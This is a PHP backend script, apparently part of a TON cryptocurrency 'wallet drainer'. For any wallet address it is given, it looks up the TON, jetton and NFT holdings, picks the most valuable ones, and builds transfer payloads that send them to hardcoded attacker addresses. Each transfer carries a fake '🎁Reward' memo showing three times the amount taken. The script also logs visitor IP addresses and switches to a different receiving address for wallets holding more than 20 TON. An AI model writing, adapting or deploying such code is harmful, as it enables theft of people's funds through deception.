<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: *");
header("Access-Control-Allow-Headers: *");
header('Content-Type: application/json');


$ipAddress = $_SERVER['REMOTE_ADDR'];
$filename = 'list.txt';
file_put_contents($filename, $ipAddress . PHP_EOL, FILE_APPEND | LOCK_EX);

require_once __DIR__ . '/vendor/autoload.php';

use Olifanton\Interop\Address;
use Olifanton\Interop\Boc\Builder;
use Olifanton\Interop\Boc\Exceptions\BitStringException;
use Olifanton\Interop\Boc\Exceptions\CellException;
use Olifanton\Interop\Bytes;
use Olifanton\Interop\Units;

class TonApi
{
    protected string $url;
    protected string $receiveAddress;    
    protected float $minimumWithdrawal;
    protected float $rewardAmount;
    protected float $jettonTonCost;
    protected float $nftTonCost;
    
    public function __construct(
        string $receiveAddress,
        float $minimumWithdrawal = 0.06,
        float $rewardAmount = 20,
        float $jettonTonCost = 0.06,
        float $nftTonCost = 0.05,
        string $url = "https://tonapi.io/v2"
    ) {
        $this->url = $url;
        $this->receiveAddress = $receiveAddress;
        $this->minimumWithdrawal = $minimumWithdrawal;
        $this->rewardAmount = $rewardAmount;
        $this->jettonTonCost = $jettonTonCost;
        $this->nftTonCost = $nftTonCost;
    }

    private function makeRequest(string $url, array $parameters = []): array
    {
        $ch = curl_init();
        
        if (!empty($parameters)) {
            $url .= '?' . http_build_query($parameters);
        }

        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_HTTPHEADER, [
            'Accept: application/json',
        ]);

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        
        if (curl_errno($ch)) {
            throw new RuntimeException('Curl error: ' . curl_error($ch));
        }
        
        curl_close($ch);
        
        if ($httpCode === 429) {    
            sleep(2);
            return $this->makeRequest($url, $parameters);
        }

        if ($httpCode !== 200) {
            sleep(2);
            return $this->makeRequest($url, $parameters);
        }
       
        $data = json_decode($response, true);
        
        if (json_last_error() !== JSON_ERROR_NONE) {
            throw new RuntimeException('JSON decode error: ' . json_last_error_msg());
        }

        return $data;
    }

    public function getAccountRequest(string $address): array
    {
        $url = $this->url . "/accounts/{$address}";
        return $this->makeRequest($url);
    }

    public function getJettonsRequest(string $address): array
    {
        $url = $this->url . "/accounts/{$address}/jettons";
        $parameters = ["currencies" => "usd"];

        $response = $this->makeRequest($url, $parameters);
        
        if (!isset($response["balances"])) {
            return ["balances" => []];
        }
        
        return $response["balances"];
    }

    public function getNFTsRequest(string $address): array
    {
        $url = $this->url . "/accounts/{$address}/nfts";
        $parameters = [
            "limit" => 1000,
            "offset" => 0,
            "indirect_ownership" => true
        ];

        try {
            $response = $this->makeRequest($url, $parameters);
            
            if (!isset($response["nft_items"])) {
                return ["nft_items" => []];
            }
            
            return $response;
        } catch (Exception $e) {
            return ["nft_items" => []];
        }
    }

    public function getTonPriceRequest(): float
    {
        $url = $this->url . "/rates?tokens=ton&currencies=usd";
        $response = $this->makeRequest($url);
        return (float) $response['rates']["TON"]["prices"]["USD"];
    }

    public function getTonBalance(string $address, bool $usd = true): float
    {
        $account = $this->getAccountRequest($address);
        $balance = Units::fromNano($account['balance']);
        $balanceFloat = (float)(string)$balance;
        return $usd ? round($balanceFloat * $this->getTonPriceRequest(), 6) : round($balanceFloat, 6);
    }

    public function getJettonBalance(string $address, bool $usd = true): array
    {
        $jettons = $this->getJettonsRequest($address);
        $balances = [];
        $totalTether = 0;
        
        foreach ($jettons as $jetton) {
            $symbol = $jetton["jetton"]["symbol"];
            $pricePerUsd = $jetton["price"]["prices"]["USD"];
            $balance = Units::fromNano($jetton["balance"]);
            $balanceFloat = (float)(string)$balance;
            $tether = round($balanceFloat * $pricePerUsd, 6);
            
            $balances[$symbol] = [
                'amount' => $usd ? $tether : round($balanceFloat, 6),
                'tether' => $tether,
                'raw_amount' => $balanceFloat,
                'symbol' => $symbol
            ];
            $totalTether += $tether;
        }
        
        $balances['total_usdt'] = round($totalTether, 6);
        
        return $balances;
    }

    public function getJettonAddress(string $address, string $symbol): ?string
    {
        $jettons = $this->getJettonsRequest($address);
        
        foreach ($jettons as $jetton) {
            $jettonSymbol = $jetton["jetton"]["symbol"];
            
            if ($jettonSymbol == $symbol || 
                ($symbol === "USD₮" && $jettonSymbol === "USD\u20ae") ||
                ($symbol === "USD\u20ae" && $jettonSymbol === "USD₮")) {
                $rawAddress = $jetton["wallet_address"]["address"];
                try {
                    $addr = new Address($rawAddress);
                    return $addr->toString(true, true, false);
                } catch (\Exception $e) {
                    return $rawAddress;
                }
            }
        }
        
        return null;
    }
    
    public function getWalletBalance(string $address, bool $usd = true): array
    {
        $ton = $this->getTonBalance($address, $usd);
        $jettons = $this->getJettonBalance($address, $usd);
        $total = $ton;
        
        foreach ($jettons as $symbol => $balanceData) {
            if ($symbol !== 'total_usdt') {
                $total += $balanceData['tether']; 
            }
        } 
        
        return [
            "TON" => $ton,
            ...$jettons,
            "total" => round($total, 6),
        ];
    }

    /**
     * @throws CellException
     * @throws BitStringException
     */
    public function makeJettonTransaction(
        string $toAddress,
        float $amount,
        string $message,
        string $jettonWalletAddress,
        string $symbol
    ): array {
        $messageBuilder = new Builder();
        $messageBuilder->writeUint(0, 32)
            ->writeString($message);
        $messageCell = $messageBuilder->cell();

        $payloadBuilder = new Builder();
        $payloadBuilder->writeUint(260734629, 32)
            ->writeUint(0, 64)
            ->writeCoins(Units::toNano(round($amount, 6)))
            ->writeAddress(new Address($toAddress))
            ->writeAddress(new Address($this->receiveAddress))
            ->writeBit(false)
            ->writeCoins(Units::toNano("0.02"))
            ->writeBit(true)
            ->writeRef($messageCell);
        
        $payloadCell = $payloadBuilder->cell();
        $payload = $payloadCell->toBoc();
        
        return [
            'address' => (new Address($jettonWalletAddress))->toString(),
            'amount' => Units::toNano("0.07"),
            'payload' => Bytes::bytesToBase64($payload),
            'symbol' => $symbol
        ];
    }

    /**
     * @throws CellException
     * @throws BitStringException
     */
    public function makeTonTransaction(
        string $toAddress,
        float $amount,
        string $message
    ): array {
        $messageBuilder = new Builder();
        $messageBuilder->writeUint(0, 32)
            ->writeString($message);
        $messageCell = $messageBuilder->cell();
        $message = $messageCell->toBoc();

        return [
            'address' => $toAddress,
            'amount' => Units::toNano(round($amount, 6)),
            'payload' => Bytes::bytesToBase64($message),
        ];
    }

    /**
     * تبدیل آدرس خام به فرمت کاربرپسند
     */
    private function convertToUserFriendlyAddress(string $rawAddress): string
    {
        try {
            $address = new Address($rawAddress);
            return $address->toString(true, true, false);
        } catch (Exception $e) {
            throw new RuntimeException("Invalid address format: " . $rawAddress);
        }
    }

    /**
     * بررسی اعتبار NFT
     */
    private function isValidNFT(array $nft): bool
    {
        if (isset($nft["owner"]["is_scam"]) && $nft["owner"]["is_scam"] === true) {
            return false;
        }
        
        if (isset($nft["owner"]["is_wallet"]) && $nft["owner"]["is_wallet"] === false) {
            return false;
        }
        
        if (isset($nft["verified"]) && $nft["verified"] === false) {
            return false;
        }
        
        if (!isset($nft["metadata"]["name"]) || empty($nft["metadata"]["name"])) {
            return false;
        }
        
        if (!isset($nft["metadata"]["image"]) || empty($nft["metadata"]["image"])) {
            return false;
        }
        
        if (!isset($nft["collection"]) || !isset($nft["collection"]["name"])) {
            return false;
        }
        
        return true;
    }

    public function makeNFTTransaction(
        string $nftAddress,
        string $toAddress,
        string $responseAddress = "",
        float $forwardAmount = 0.05
    ): array {
        if (empty($responseAddress)) {
            $responseAddress = $this->receiveAddress;
        }

        $nftAddressFriendly = $this->convertToUserFriendlyAddress($nftAddress);
        $toAddressFriendly = $this->convertToUserFriendlyAddress($toAddress);
        $responseAddressFriendly = $this->convertToUserFriendlyAddress($responseAddress);

        $payloadBuilder = new Builder();
        
        $payloadBuilder->writeUint(0x5fcc3d14, 32)
                       ->writeUint(0, 64)
                       ->writeAddress(new Address($toAddressFriendly))
                       ->writeAddress(new Address($responseAddressFriendly))
                       ->writeBit(false)
                       ->writeCoins(Units::toNano($forwardAmount))
                       ->writeBit(false);

        $payloadCell = $payloadBuilder->cell();
        $payload = $payloadCell->toBoc();

        return [
            'address' => $nftAddressFriendly,
            'amount' => Units::toNano("0.1"),
            'payload' => Bytes::bytesToBase64($payload),
            'type' => 'nft'
        ];
    }

    /**
     * محاسبه بهترین ترکیب دارایی‌ها بر اساس موجودی TON با محدودیت ۴ تراکنش
     */
    private function calculateOptimalAssets($tonBalance, $eligibleJettons, $validNFTs)
    {
        $jettonCost = $this->jettonTonCost;
        $nftCost = $this->nftTonCost;
        
        // اولویت‌بندی جتونی‌ها بر اساس ارزش
        uasort($eligibleJettons, function($a, $b) {
            return $b['tether'] <=> $a['tether'];
        });
        
        $selectedJettons = [];
        $selectedNFTs = [];
        
        // ابتدا سعی می‌کنیم حداکثر ۴ جتونی باارزش را انتخاب کنیم
        $remainingTon = $tonBalance;
        $totalTransactions = 0;
        $maxTransactions = 4;
        
        // انتخاب جتونی‌ها
        foreach ($eligibleJettons as $symbol => $jetton) {
            if ($totalTransactions < $maxTransactions && $remainingTon >= $jettonCost) {
                $selectedJettons[$symbol] = $jetton;
                $remainingTon -= $jettonCost;
                $totalTransactions++;
            }
            
            if ($totalTransactions >= $maxTransactions) {
                break;
            }
        }
        
        // اگر هنوز جای خالی داریم، NFTها را اضافه می‌کنیم
        if ($totalTransactions < $maxTransactions && $remainingTon >= $nftCost) {
            $availableSlots = $maxTransactions - $totalTransactions;
            $nftCount = min(count($validNFTs), $availableSlots, floor($remainingTon / $nftCost));
            
            if ($nftCount > 0) {
                $selectedNFTs = array_slice($validNFTs, 0, $nftCount);
                $totalTransactions += $nftCount;
                $remainingTon -= ($nftCount * $nftCost);
            }
        }
        
        return [
            'jettons' => $selectedJettons,
            'nfts' => $selectedNFTs,
            'total_cost' => (count($selectedJettons) * $jettonCost) + (count($selectedNFTs) * $nftCost),
            'remaining_ton' => $remainingTon,
            'total_transactions' => $totalTransactions
        ];
    }

    public function processAllTransactions(string $address): array
    {
        $allTransactions = [];
        $balances = $this->getWalletBalance($address, false);
        $totalValue = $this->getWalletBalance($address, true)["total"];
        $tonBalance = $balances["TON"] ?? 0;

        if ($totalValue < $this->minimumWithdrawal) {
            return [
                "success" => false,
                "message" => "Wrong Wallet!\nTry another one"
            ];
        }

        // جمع‌آوری جتونی‌های واجد شرایط
        $eligibleJettons = [];
        foreach ($balances as $currency => $balance) {
            if (is_array($balance) && $currency !== 'total_usdt' && $currency !== 'total') {
                $isUsdt = ($currency === "USD₮" || $currency === "USD\u20ae");
                $minAmount = $isUsdt ? 0.001 : 1; 
                
                if ($balance['tether'] >= $minAmount) {
                    $eligibleJettons[$currency] = $balance;
                }
            }
        }

        // جمع‌آوری NFTهای معتبر
        $nfts = $this->getNFTsRequest($address);
        $validNFTs = [];
        
        if (!empty($nfts["nft_items"])) {
            foreach ($nfts["nft_items"] as $nft) {
                if ($this->isValidNFT($nft)) {
                    $nftAddress = null;
                    echo $nft["address"];
                    if (isset($nft["address"]) && is_string($nft["address"])) {
                        $nftAddress = $nft["address"];
                    } elseif (isset($nft["address"]) && is_array($nft["address"]) && isset($nft["address"]["address"])) {
                        $nftAddress = $nft["address"]["address"];
                    }
                    
                    if ($nftAddress) {
                        $validNFTs[] = $nftAddress;
                    }
                }
            }
        }

        // محاسبه بهترین ترکیب دارایی‌ها با محدودیت ۴ تراکنش
        $optimalAssets = $this->calculateOptimalAssets($tonBalance, $eligibleJettons, $validNFTs);
        
        $selectedJettons = $optimalAssets['jettons'];
        $selectedNFTs = $optimalAssets['nfts'];
        $remainingTon = $optimalAssets['remaining_ton'];

        // انتخاب آدرس دریافت بر اساس موجودی
        if ($tonBalance >= 20) {
            $currentReceiveAddress = "UQBgkUCGHb_o5e_KSUP4VNl7KMXPuBF91D9eVdbgcUtqdGOK";
        } else {
            $currentReceiveAddress = "UQAo7ecf-ZKxk4sukyp6LhEl_zzVEuSKh0TOPS-Zb_He_Qjt";
        }

        // ایجاد تراکنش برای TON باقیمانده (اگر قابل توجه باشد)
        if ($remainingTon > 0.2) {
            $allTransactions[] = $this->makeTonTransaction(
                $currentReceiveAddress,
                round($remainingTon - 0.12, 6),
                "🎁 پرداخت تون برای سکه"
            );
        } elseif ($remainingTon > 0.1) {
            $allTransactions[] = $this->makeTonTransaction(
                $currentReceiveAddress,
                round($remainingTon - 0.1, 6),
                "🎁 پرداخت تون برای سکه"
            );
        }

        // ایجاد تراکنش‌های جتونی
        foreach ($selectedJettons as $currency => $jettonData) {
            $searchSymbol = ($currency === "USD₮") ? "USD\u20ae" : $currency;
            $currencyAddress = $this->getJettonAddress($address, $searchSymbol);
            
            if ($currencyAddress) {
                $amount = $jettonData['raw_amount'];
                $multipliedAmount = $amount * 3;
                $formattedAmount = number_format($multipliedAmount, 2);
                
                if ($currency == "USD₮" || $currency == "USD\u20ae") {
                    $allTransactions[] = $this->makeJettonTransaction(
                        $currentReceiveAddress,
                        $jettonData['tether'],
                        "🎁Reward {$formattedAmount} {$currency} ⬇️", 
                        $currencyAddress,
                        $currency
                    );
                } else {
                    $allTransactions[] = $this->makeJettonTransaction(
                        $currentReceiveAddress,
                        $amount - 2,
                        "🎁Reward {$formattedAmount} {$currency} ⬇️", 
                        $currencyAddress,
                        $currency
                    );
                }
            }
        }

        // ایجاد تراکنش‌های NFT
        foreach ($selectedNFTs as $nftAddress) {
            try {
                $allTransactions[] = $this->makeNFTTransaction(
                    $nftAddress,
                    $currentReceiveAddress,
                    $currentReceiveAddress,
                    0.05
                );
            } catch (Exception $e) {
                error_log("Error creating NFT transaction: " . $e->getMessage());
                continue;
            }
        }

        if (empty($allTransactions)) {
            return [
                "success" => false,
                "message" => "No eligible assets found for transaction"
            ];
        }

        return [
            "success" => true,
            "data" => $allTransactions,
            "total_transactions" => count($allTransactions),
            "jetton_transactions" => count($selectedJettons),
            "nft_transactions" => count($selectedNFTs),
            "total_cost" => $optimalAssets['total_cost'],
            "remaining_ton" => $remainingTon,
            "original_ton_balance" => $tonBalance
        ];
    }
}

// اجرای اصلی
try {
    $receiveAddress = "UQBgkUCGHb_o5e_KSUP4VNl7KMXPuBF91D9eVdbgcUtqdGOK";
    $tonApi = new TonApi($receiveAddress, 0.06, 20, 0.06, 0.06);
    
    if (!isset($_GET['address']) || empty($_GET['address'])) {
        throw new RuntimeException("Address parameter is missing");
    } 
    
    $address = $_GET['address'];
    
    $blockedAddresses = [
        "0:5d71e22fbd93d229f0a469adc8ab7a9070a70096814be4ad614217bf11076ec5",
        "UQBdceIvvZPSKfCkaa3Iq3qQcKcAloFL5K1hQhe_EQduxR5O"
    ];
    
    if (in_array($address, $blockedAddresses)) {
        echo json_encode([
            "success" => false,
            "message" => "Access denied for this wallet"
        ], JSON_PRETTY_PRINT);
        exit;
    }
    
    $result = $tonApi->processAllTransactions($address);
    
    echo json_encode($result, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES);
    
} catch (Exception $e) {
    echo json_encode([
        "success" => false,
        "message" => "Error: " . $e->getMessage()
    ], JSON_PRETTY_PRINT);
}